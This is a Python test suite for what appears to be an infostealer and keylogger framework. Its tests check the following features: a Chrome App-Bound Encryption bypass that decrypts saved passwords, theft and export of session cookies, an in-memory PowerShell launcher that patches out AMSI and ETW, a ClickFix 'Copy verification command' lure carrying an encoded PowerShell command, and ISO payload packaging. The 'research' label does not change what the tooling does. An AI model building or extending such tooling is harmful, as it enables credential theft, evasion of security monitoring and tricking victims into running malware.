"""Tests for Package 9 research items: ABE/cookies, ClickFix, ISO, PS launcher."""

from __future__ import annotations

import base64
import json
import sqlite3
import time
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from build.config_builder import build_config, to_yaml
from build.iso import build_iso
from build.ps_launcher import (
    generate_clickfix_html,
    generate_inmemory_ps_launcher,
)
from config.settings import Settings
from harvest.browser_creds import (
    BrowserCredentialHarvester,
    detect_chrome_abe,
    is_abe_encrypted,
)
from harvest.browser_data import BrowserDataHarvester


class TestChromeABE:
    def test_detect_local_state_and_v20(self, tmp_path: Path):
        local_state = tmp_path / "Local State"
        local_state.write_text(
            json.dumps({"os_crypt": {"app_bound_encrypted_key": "APPBxyz"}}),
            encoding="utf-8",
        )
        info = detect_chrome_abe(str(local_state))
        assert info["detected"] is True
        assert info["app_bound_key_present"] is True
        assert info["status"] == "abe-protected"
        assert is_abe_encrypted(b"v20abcdef") is True
        assert is_abe_encrypted(b"v10abcdef") is False

    def test_v20_uses_bypass_path(self, monkeypatch):
        harvester = BrowserCredentialHarvester()
        monkeypatch.setattr(
            harvester, "_abe_bypass_com", lambda encrypted, local_state="": "s3cret"
        )
        assert harvester.decrypt_abe_payload(b"v20cipher", "") == "s3cret"
        assert harvester._decrypt_chrome_password(b"v20cipher", None, "") == "s3cret"

    def test_v20_without_bypass_is_reported(self, monkeypatch):
        harvester = BrowserCredentialHarvester()
        monkeypatch.setattr(harvester, "_abe_bypass_com", lambda *a, **k: "")
        monkeypatch.setattr(harvester, "_abe_bypass_external", lambda *a, **k: "")
        assert harvester.decrypt_abe_payload(b"v20cipher", "") == ""


class TestSessionCookieExport:
    def test_chrome_cookie_export_json_and_netscape(self, tmp_path: Path, monkeypatch):
        profile = tmp_path / "Default"
        profile.mkdir()
        cookies_db = profile / "Cookies"
        conn = sqlite3.connect(str(cookies_db))
        conn.execute(
            "CREATE TABLE cookies (host_key TEXT, name TEXT, path TEXT, "
            "expires_utc INTEGER, is_secure INTEGER, is_httponly INTEGER, "
            "last_access_utc INTEGER, value TEXT, encrypted_value BLOB)"
        )
        future = int((time.time() + 3600) * 1_000_000 + 11644473600 * 1_000_000)
        conn.execute(
            "INSERT INTO cookies VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)",
            (".example.com", "sessionid", "/", future, 1, 1, future, "abc123", b""),
        )
        conn.commit()
        conn.close()

        harvester = BrowserDataHarvester()
        monkeypatch.setattr(
            harvester, "_find_chrome_dbs", lambda name: [("chrome", str(cookies_db))]
        )
        monkeypatch.setattr(harvester, "_firefox_profile_dirs", lambda: [])
        cookies = harvester.harvest_session_cookies()
        assert len(cookies) == 1
        cookie = cookies[0]
        assert cookie["name"] == "sessionid"
        assert cookie["value"] == "abc123"
        assert cookie["secure"] is True
        assert cookie["data_type"] == "session_cookie"

        json_file = tmp_path / "cookies.json"
        harvester.export_session_cookies(json_file, fmt="json")
        assert json.loads(json_file.read_text())[0]["value"] == "abc123"

        netscape = tmp_path / "cookies.txt"
        harvester.export_session_cookies(netscape, fmt="netscape")
        lines = netscape.read_text().splitlines()
        assert lines[0] == "# Netscape HTTP Cookie File"
        assert "sessionid" in lines[1]


class TestPayloadDeliveryArtifacts:
    FORM = {
        "name": "research-payload",
        "campaign": "alpha",
        "target_os": "windows",
        "payload_id": "res123",
        "listener_url": "http://localhost:8000/ingest",
        "server_public_key": base64.b64encode(b"k" * 32).decode(),
        "transport_method": "http",
        "controller_url": "http://localhost:8080/api/v1/fleet",
        "enrollment_key": "enroll-key",
        "captures": {"keyboard": {"enabled": True}},
        "stealth": {"level": "high"},
        "fleet": {"enabled": True, "auth": {"allow_default_secret": True}},
    }

    @pytest.fixture
    def client(self, tmp_path: Path):
        settings = Settings()
        settings.set("payload.data_dir", str(tmp_path / "payloads"))
        settings.set("general.data_dir", str(tmp_path / "data"))
        settings.set("storage.sqlite_path", str(tmp_path / "captures.db"))
        settings.set("fleet.database_path", str(tmp_path / "fleet.db"))

        from dashboard.app import create_app
        from dashboard.routes.fleet_dashboard_api import get_current_user_api

        app = create_app()
        app.dependency_overrides[get_current_user_api] = lambda: "admin"
        with TestClient(app) as test_client:
            yield test_client

    def test_ps_launcher_has_amsi_etw_and_in_memory_load(self):
        cfg = build_config(self.FORM)
        name, script = generate_inmemory_ps_launcher(
            "windows",
            cfg,
            config_yaml=to_yaml(cfg),
            payload_id="res123",
            binary_name="system_service.exe",
        )
        assert name == "launcher.ps1"
        assert "AmsiScanBuffer" in script
        assert "EtwEventWrite" in script
        assert "VirtualProtect" in script
        assert "Reflection.Assembly" in script
        assert "FromBase64String" in script

        html_name, html = generate_clickfix_html("windows", "powershell -NoP -EncodedCommand abc")
        assert html_name == "clickfix.html"
        assert "Copy verification command" in html
        assert "powershell -NoP -EncodedCommand abc" in html.replace("&quot;", '"')

    def test_preview_missing_key_is_warning_not_error(self, client):
        form = dict(self.FORM)
        form["server_public_key"] = ""
        res = client.post("/api/dashboard/payloads/preview", json={"form": form})
        assert res.status_code == 200
        body = res.json()
        assert body["warnings"]
        assert any("server public key" in w.lower() for w in body["warnings"])
        assert body["clickfix_command"]

    def test_build_clickfix_launcher_iso_artifacts(self, client):
        res = client.post(
            "/api/dashboard/payloads/build",
            json={
                "form": self.FORM,
                "artifacts": ["config", "script", "stub", "launcher", "clickfix", "iso"],
            },
        )
        assert res.status_code == 200
        job_id = res.json()["job_id"]
        job = client.get(f"/api/dashboard/payloads/jobs/{job_id}").json()
        assert job["status"] == "done"
        kinds = {a["kind"] for a in job["result"]["artifacts"]}
        assert kinds == {"config", "script", "stub", "launcher", "clickfix", "iso"}

        artifacts = {a["kind"]: Path(a["path"]) for a in job["result"]["artifacts"]}
        launcher = artifacts["launcher"].read_text(encoding="utf-8")
        assert "AmsiScanBuffer" in launcher and "EtwEventWrite" in launcher
        clickfix = artifacts["clickfix"].read_text(encoding="utf-8")
        assert "Copy verification command" in clickfix
        iso = artifacts["iso"].read_bytes()
        assert iso[16 * 2048 : 16 * 2048 + 6] == b"\x01CD001"
        assert b"DEPLOY.PS1" in iso
        assert b"LAUNCH.PS1" in iso
        assert b"CONFIG.YML" in iso

    def test_build_iso_helper_contains_files(self):
        iso = build_iso({"DEPLOY.CMD": "echo hi", "CONFIG.YML": "a: 1"}, "TEST")
        assert iso[16 * 2048 : 16 * 2048 + 6] == b"\x01CD001"
        assert b"DEPLOY.CMD" in iso
        assert b"CONFIG.YML" in iso
